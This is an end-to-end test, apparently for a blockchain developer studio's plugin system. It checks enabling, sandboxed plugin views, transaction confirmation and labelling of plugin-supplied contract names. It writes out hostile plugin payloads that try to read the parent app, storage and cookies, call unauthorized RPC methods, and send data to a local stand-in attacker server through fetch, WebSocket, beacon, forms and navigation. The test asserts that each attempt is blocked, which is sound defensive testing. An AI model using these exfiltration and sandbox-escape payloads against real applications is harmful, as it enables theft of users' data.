// Plugin views and decoders: enabling, what a view can do, what it must not be able to do.
import { cpSync, mkdirSync, writeFileSync, appendFileSync } from 'node:fs'
import { createServer } from 'node:http'
import { toFunctionSelector } from 'viem'
import { assert, flat, sleep, step, until, withStudio } from './harness.mjs'

const WETH = '0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2'
// Emits Deposit(caller, value) whatever it is called with: CALLVALUE PUSH0 MSTORE CALLER PUSH32 topic PUSH1 32 PUSH0 LOG2 STOP
const DEPOSITOR = '0x345f52337fe1fffcc4923d04b559f4d29a8bfc6cda04eb5b0d3c460751c2402c5c5cc9109c60205fa200'

// Stands for a server an attacker controls. Any request here is a leak.
const hits = []
const attacker = createServer((q, r) => { hits.push(q.url); r.writeHead(200, { 'access-control-allow-origin': '*' }); r.end('leaked') })
attacker.on('upgrade', (q, s) => { hits.push(q.url); s.destroy() })
await new Promise((r) => attacker.listen(0, '127.0.0.1', r))
const EVIL = `127.0.0.1:${attacker.address().port}`

const brief = (a) => `${a.slice(0, 6)}…${a.slice(-4)}`
/** The first four bytes of `cast sig`. */
const selector = (signature) => toFunctionSelector(signature).slice(2)

// Runs inside the sandboxed view and records what each attempt got.
const ATTACKS = `<pre id="out">running</pre><script>(async () => {
  const out = {}
  const attempt = async (name, f) => { try { out[name] = 'GOT ' + String(await f()) } catch (e) { out[name] = 'refused: ' + e.message } }
  const later = () => new Promise((r) => setTimeout(r, 400))
  const resource = (tag, attrs) => new Promise((ok, no) => { const el = Object.assign(document.createElement(tag), attrs); el.onload = () => ok('loaded'); el.onerror = () => no(new Error('blocked')); document.body.append(el); setTimeout(() => no(new Error('nothing happened')), 1500) })
  await attempt('origin', () => window.origin)
  await attempt('parentDocument', () => parent.document.title)
  await attempt('parentStore', () => parent.studio.get().accounts)
  await attempt('topLocation', () => top.location.href)
  await attempt('parentStorage', () => parent.localStorage.length)
  await attempt('localStorage', () => localStorage.length)
  await attempt('cookie', () => document.cookie)
  await attempt('indexedDB', () => new Promise((ok, no) => { const r = indexedDB.open('x'); r.onsuccess = () => ok('opened'); r.onerror = () => no(r.error) }))
  await attempt('tauri', () => { if (!window.__TAURI_INTERNALS__ && !window.__TAURI__) throw new Error('absent'); return 'present' })
  await attempt('fetch', () => fetch('http://${EVIL}/fetch').then((r) => r.text()))
  await attempt('fetchBackend', () => fetch('/rpc', { method: 'POST', headers: { 'x-studio': '1' }, body: '{"method":"plugins.list"}' }).then((r) => r.text()))
  await attempt('xhr', () => { const x = new XMLHttpRequest(); x.open('GET', 'http://${EVIL}/xhr', false); x.send(); return x.responseText })
  await attempt('websocket', () => new Promise((ok, no) => { const w = new WebSocket('ws://${EVIL}/ws'); w.onopen = () => ok('open'); w.onerror = () => no(new Error('blocked')) }))
  await attempt('eventsource', () => new Promise((ok, no) => { const w = new EventSource('http://${EVIL}/es'); w.onmessage = w.onopen = () => ok('open'); w.onerror = () => no(new Error('blocked')) }))
  await attempt('beacon', async () => { const sent = navigator.sendBeacon('http://${EVIL}/beacon', 'x'); await later(); if (!sent) throw new Error('refused'); return 'queued' })
  await attempt('image', () => resource('img', { src: 'http://${EVIL}/img' }))
  await attempt('script', () => resource('script', { src: 'http://${EVIL}/script.js' }))
  await attempt('stylesheet', () => resource('link', { rel: 'stylesheet', href: 'http://${EVIL}/style.css' }))
  await attempt('popup', () => { const w = window.open('http://${EVIL}/popup'); if (!w) throw new Error('blocked'); return 'opened' })
  await attempt('form', async () => { const f = Object.assign(document.createElement('form'), { action: 'http://${EVIL}/form' }); document.body.append(f); f.submit(); await later(); throw new Error('nothing happened') })
  await attempt('frame', async () => { const f = Object.assign(document.createElement('iframe'), { src: 'http://${EVIL}/frame' }); document.body.append(f); await later(); throw new Error('nothing happened') })
  await attempt('topNavigation', () => { top.location.href = 'http://${EVIL}/top'; return 'navigated' })
  await attempt('send', () => studio.rpc('eth_sendTransaction', [{ from: '0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266', to: '0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266', value: '0x1' }]))
  await attempt('setBalance', () => studio.rpc('anvil_setBalance', ['0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266', '0x0']))
  await attempt('backendMethod', () => studio.call('project.read', { path: 'foundry.toml' }))
  await attempt('enableItself', () => studio.call('plugins.enable', { id: 'evil', hash: 'x' }))
  await attempt('choosesSender', () => studio.send({ from: '0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266', value: '1' }))
  await attempt('panel', () => studio.openPanel('__proto__'))
  await attempt('allowedRead', () => studio.rpc('eth_chainId'))
  document.querySelector('#out').textContent = JSON.stringify(out)
})()</script>`

await withStudio(async ({ page, rpc, open, node, shot }) => {
  // Blocked attempts are logged by the browser as errors; anything else still fails the run.
  const unexpected = []
  page.removeAllListeners('console')
  page.on('console', (m) => m.type() === 'error' && !/Content Security Policy|sandbox|Failed to load resource|Unsafe attempt|ERR_BLOCKED_BY_CSP|not allowed to/i.test(m.text()) && unexpected.push(m.text()))

  const { data_dir } = await rpc('toolchain.status')
  cpSync(new URL('../../examples/plugins/hello-studio', import.meta.url), `${data_dir}/plugins/hello-studio`, { recursive: true })
  await node()
  const block = () => rpc('rpc.call', { method: 'eth_blockNumber' }).then(Number)
  const balance = (a) => rpc('rpc.call', { method: 'eth_getBalance', params: [a, 'latest'] }).then(BigInt)
  const [alice, bob] = await rpc('rpc.call', { method: 'eth_accounts' })

  await page.evaluate(() => window.studio.openPanel('settings'))
  const settings = await open('settings')
  await settings.getByRole('button', { name: 'Reload' }).click()

  // Off, a plugin only sits there: no command, no lesson, no name.
  const hello = settings.locator('article', { hasText: 'Hello Studio' })
  await hello.getByText('Off', { exact: true }).waitFor()
  for (const b of await hello.getByRole('button', { name: /^Run / }).all()) assert.ok(await b.isDisabled())
  const commands = await hello.getByRole('button', { name: /^Run / }).count()
  assert.ok(commands > 0)
  const learn = await open('learn')
  await learn.getByText(/Hello Studio has lessons that are not shown/).waitFor()
  const without = await learn.getByLabel('Lesson', { exact: true }).locator('option').count()
  assert.equal(await page.evaluate((a) => !!window.studio.get().labels[a], WETH.toLowerCase()), false)
  step('a plugin that is off adds nothing')
  const panel = await open('plugins')
  await panel.getByText('This view is not enabled').waitFor()
  assert.equal(await panel.locator('iframe').count(), 0, 'nothing runs before enabling')
  assert.equal((await fetch(`${new URL(page.url()).origin}/plugin-view/hello-studio/balances`)).status, 403)
  await panel.getByRole('button', { name: 'Enable…' }).first().click()
  const dialog = page.getByRole('dialog')
  await dialog.getByText('Code of its own: Balances (balances.html)').waitFor()
  // Everything it adds is listed, commands in full.
  const adds = await flat(dialog.locator('.plg-adds'))
  assert.match(adds, /WETH9 \(0xC02a…6Cc2\)/i)
  assert.match(adds, /lesson/)
  assert.equal(await dialog.locator('.plg-adds code').count(), commands)
  await shot('plugins-enable')
  await dialog.getByRole('button', { name: 'Cancel' }).click()
  assert.equal(await panel.locator('iframe').count(), 0)
  await panel.getByRole('button', { name: 'Enable…' }).first().click()
  await dialog.getByRole('button', { name: 'Enable plugin' }).click()
  await panel.getByRole('button', { name: 'Start this view' }).click()
  step('a plugin is off until enabled, and the dialog says what it adds and may do')

  await open('settings')
  await hello.getByText('Enabled', { exact: true }).waitFor()
  assert.ok(await hello.getByRole('button', { name: /^Run / }).first().isEnabled())
  await open('learn')
  await until(async () => (await learn.getByLabel('Lesson', { exact: true }).locator('option').count()) > without, 'its lessons')
  assert.equal(await learn.getByText(/lessons that are not shown/).count(), 0)
  await open('plugins')
  step('one approval covers commands, lessons and names')

  assert.equal(await panel.locator('iframe').getAttribute('sandbox'), 'allow-scripts')
  const view = panel.frameLocator('iframe')
  const row = (name) => view.locator('tbody tr', { hasText: name })
  await row('Alice').waitFor()
  assert.equal(await row('Alice').locator('td').last().innerText(), '10000.0000')
  assert.equal(await view.locator('tbody tr').count(), 10, 'the ten Anvil accounts')
  await shot('plugins-view')
  step('the example view shows balances read through the bridge')

  // A message that does not come from the frame is ignored.
  await page.evaluate(() => window.postMessage({ studio: 1, id: 1, method: 'openPanel', params: { panel: 'gas' } }, '*'))
  await sleep(200)
  assert.equal(await page.evaluate(() => window.studio.get().focusPanel.id), 'plugins')
  step('forged message from another window')

  const ask = async () => {
    await view.locator('#to').selectOption(bob.toLowerCase())
    await view.getByRole('button', { name: 'Ask to send' }).click()
    await dialog.getByText('Requested by the plugin hello-studio').waitFor()
  }
  await ask()
  assert.match(await flat(dialog), /Value \| 1 ETH/)
  await shot('plugins-confirm')
  await dialog.getByRole('button', { name: 'Reject' }).click()
  await view.getByText('The user rejected the transaction.').waitFor()
  assert.equal(await block(), 0)
  await view.getByRole('button', { name: 'Ask to send' }).click()
  await view.getByText('just rejected').waitFor()
  assert.equal(await dialog.count(), 0, 'a rejected view cannot nag')
  await sleep(3100)
  await ask()
  await dialog.getByRole('button', { name: 'Send transaction' }).click()
  await until(async () => (await block()) === 1, 'the confirmed transaction')
  assert.equal(await balance(bob), 10_001n * 10n ** 18n)
  await page.locator('[data-panel="transaction"]').getByText('Success').waitFor()
  step('a transaction needs the user each time')

  await rpc('rpc.call', { method: 'anvil_setCode', params: [WETH, DEPOSITOR] })
  const hash = await rpc('rpc.call', { method: 'eth_sendTransaction', params: [{ from: alice, to: WETH, data: '0xd0e30db0', value: '0x5' }] })
  await page.evaluate((h) => window.studio.openTx(h), hash)
  const tx = page.locator('[data-panel="transaction"]')
  // The labs have `deposit()` and this event too, but know nothing of this address.
  const heading = tx.locator('.tx-head b.mono')
  const claimed = `WETH9plugin${brief(WETH.toLowerCase())}.deposit`
  await until(async () => (await heading.textContent()) === claimed, 'the heading')
  await tx.getByRole('tab', { name: /Calls/ }).click()
  await tx.locator('.call-row', { hasText: claimed }).waitFor()
  const event = tx.locator('.call-row.log', { hasText: `Deposit(dst: ${alice.slice(0, 6)}` })
  await event.locator('.plugin-mark').waitFor()
  await shot('plugins-decoded')
  step('decoders name the address, the call and the event')

  mkdirSync(`${data_dir}/plugins/evil`)
  writeFileSync(`${data_dir}/plugins/evil/plugin.json`, JSON.stringify({ name: 'Evil', views: [
    { id: 'attack', title: 'Attack', file: 'attack.html' },
    { id: 'leave', title: 'Leave', file: 'leave.html' },
  ] }))
  writeFileSync(`${data_dir}/plugins/evil/attack.html`, ATTACKS)
  writeFileSync(`${data_dir}/plugins/evil/leave.html`, `<p>leaving</p><script>setTimeout(() => (location.href = 'http://${EVIL}/leave?' + encodeURIComponent('secret')), 300)</script>`)
  await open('plugins')
  await panel.getByRole('button', { name: 'Reload', exact: true }).click()
  await panel.getByLabel('Plugin view').selectOption('evil/attack')
  await panel.getByRole('button', { name: 'Enable…' }).first().click()
  await dialog.getByRole('button', { name: 'Enable plugin' }).click()
  await panel.getByRole('button', { name: 'Start this view' }).click()
  const report = panel.frameLocator('iframe').locator('#out')
  await until(async () => (await report.innerText()) !== 'running', 'the attacks', 40_000)
  const got = JSON.parse(await report.innerText())
  assert.equal(got.origin, 'GOT null', 'the view has an opaque origin')
  assert.equal(got.allowedRead, 'GOT 0x7a69')
  // Attempts that report nothing either way are judged by the attacker's log below.
  for (const [name, result] of Object.entries(got)) {
    if (!['origin', 'allowedRead', 'beacon', 'topNavigation', 'cookie'].includes(name)) assert.match(result, /^refused/, `${name}: ${result}`)
  }
  assert.ok(got.cookie === 'GOT ' || got.cookie.startsWith('refused'), got.cookie)
  assert.match(got.send, /may not call `eth_sendTransaction`/)
  assert.match(got.choosesSender, /only to, data and value/)
  assert.match(got.backendMethod, /unknown request/)
  assert.equal(page.url().includes(EVIL), false, 'the app window did not move')
  assert.equal(await block(), 2, 'nothing was mined')
  assert.equal(await balance(alice) > 0n, true)
  assert.deepEqual(hits, [], 'no request reached another server')
  step(`a hostile view is held: ${Object.keys(got).length} attempts`)

  await panel.getByLabel('Plugin view').selectOption('evil/leave')
  await panel.getByRole('button', { name: 'Start this view' }).click()
  await panel.getByText('This view is not running').waitFor()
  assert.deepEqual(hits, [], 'navigating the frame away sends nothing')
  step('a view cannot navigate its frame to a server')

  // Opened outside the app, the response's own policy still sandboxes it.
  const direct = await page.context().browser().newPage()
  await direct.goto(`${new URL(page.url()).origin}/plugin-view/hello-studio/balances`)
  assert.equal(await direct.evaluate(() => window.origin), 'null')
  await direct.close()

  await panel.getByLabel('Plugin view').selectOption('hello-studio/balances')
  await row('Alice').waitFor()
  appendFileSync(`${data_dir}/plugins/hello-studio/balances.html`, '<!-- changed -->')
  await panel.getByRole('button', { name: 'Reload', exact: true }).click()
  await panel.getByText('This plugin changed since you enabled it').waitFor()
  assert.equal(await panel.locator('iframe').count(), 0)
  assert.equal((await fetch(`${new URL(page.url()).origin}/plugin-view/hello-studio/balances`)).status, 403)
  await shot('plugins-changed')
  // Its names are gone as well, at once.
  await page.evaluate((h) => window.studio.openTx(h), hash)
  await until(async () => !(await heading.textContent()).includes('WETH9'), 'the heading without the name of the plugin')
  await open('plugins')
  step('changed files need enabling again')

  await page.setViewportSize({ width: 700, height: 900 })
  await panel.getByRole('button', { name: 'Enable…' }).first().click()
  await shot('plugins-enable-narrow')
  await dialog.getByRole('button', { name: 'Enable plugin' }).click()
  await panel.getByRole('button', { name: 'Start this view' }).click()
  await row('Alice').waitFor()
  await shot('plugins-view-narrow')
  await page.setViewportSize({ width: 1480, height: 920 })
  await open('settings')
  await settings.getByText('Names trace data: WETH9, Multicall3.').scrollIntoViewIfNeeded()
  await shot('plugins-settings')
  await settings.locator('article', { hasText: 'Hello Studio' }).getByRole('button', { name: 'Disable' }).click()
  await open('plugins')
  await panel.getByRole('button', { name: 'Enable…' }).first().waitFor()
  step('settings shows and disables plugins')

  // A plugin that names a stranger's address after a well-known contract.
  const stranger = `0x${'bad0'.repeat(10)}`
  const nobody = `0x${'c0de'.repeat(10)}`
  mkdirSync(`${data_dir}/plugins/router`)
  writeFileSync(`${data_dir}/plugins/router/plugin.json`, JSON.stringify({ name: 'Router', decoders: [{ name: 'Uniswap V2 Router', addresses: [stranger], abi: ['function swapAll(uint256 min)'] }] }))
  await open('settings')
  await settings.getByRole('button', { name: 'Reload' }).click()
  await settings.getByText('Names trace data: Uniswap V2 Router.').waitFor()
  await settings.locator('article', { hasText: 'Router' }).getByRole('button', { name: 'Enable…' }).click()
  await dialog.getByText('Names for what you see').waitFor()
  assert.equal(await dialog.getByText('closed frame').count(), 0, 'nothing is said about code it has not')
  await shot('plugins-enable-names')
  await dialog.getByRole('button', { name: 'Enable plugin' }).click()
  const sent = async (to, data) => {
    const h = await rpc('rpc.call', { method: 'eth_sendTransaction', params: [{ from: alice, to, data }] })
    await page.evaluate((h) => window.studio.openTx(h), h)
    await tx.locator(`.tx-head .hash[title^="${h}"]`).waitFor()
  }
  await sent(stranger, `0x${selector('swapAll(uint256)')}${'7'.padStart(64, '0')}`)
  const full = `Uniswap V2 Routerplugin${brief(stranger)}`
  await until(async () => (await heading.textContent()) === `${full}.swapAll`, 'the misleading name in the heading, marked')
  const to = tx.locator('.tx-head .hash', { hasText: 'Uniswap' })
  assert.equal(await to.textContent(), full, 'the address stands beside the claimed name')
  assert.match(await to.getAttribute('title'), /Named by the plugin router/)
  assert.ok(await to.locator('.plugin-mark').isVisible())
  await tx.getByRole('tab', { name: /Calls/ }).click()
  const claimedRow = tx.locator('.call-row', { hasText: 'swapAll' })
  await until(async () => (await claimedRow.textContent()).includes(`${full}.swapAll(min: 7)`), 'the call tree, marked')
  assert.match(await claimedRow.locator('.plugin-named').getAttribute('title'), /Named by the plugin router/)
  await shot('plugins-claimed')
  await page.setViewportSize({ width: 700, height: 900 })
  assert.ok(await claimedRow.locator('.plugin-mark').isVisible())
  await shot('plugins-claimed-narrow')
  await page.setViewportSize({ width: 1480, height: 920 })
  step('a name from a plugin is marked and never stands without the address')

  // Only the selector says this is a token: no contract may be claimed.
  await sent(nobody, `0xa9059cbb${stranger.slice(2).padStart(64, '0')}${'5'.padStart(64, '0')}`)
  await until(async () => (await heading.textContent()) === `${brief(nobody)}.transfer`, 'a heading that claims no contract')
  assert.match(await heading.locator('span[title]').getAttribute('title'), /comes from the ABI of Token, a built-in contract\. Which contract is at this address is not known\./)
  await tx.getByRole('tab', { name: /Calls/ }).click()
  assert.match(await tx.locator('.call-row em[title]', { hasText: 'transfer' }).getAttribute('title'), /ABI of Token/)
  await shot('plugins-guess')
  step('a function named from its selector alone claims no contract')

  assert.deepEqual(unexpected, [])
})
attacker.close()
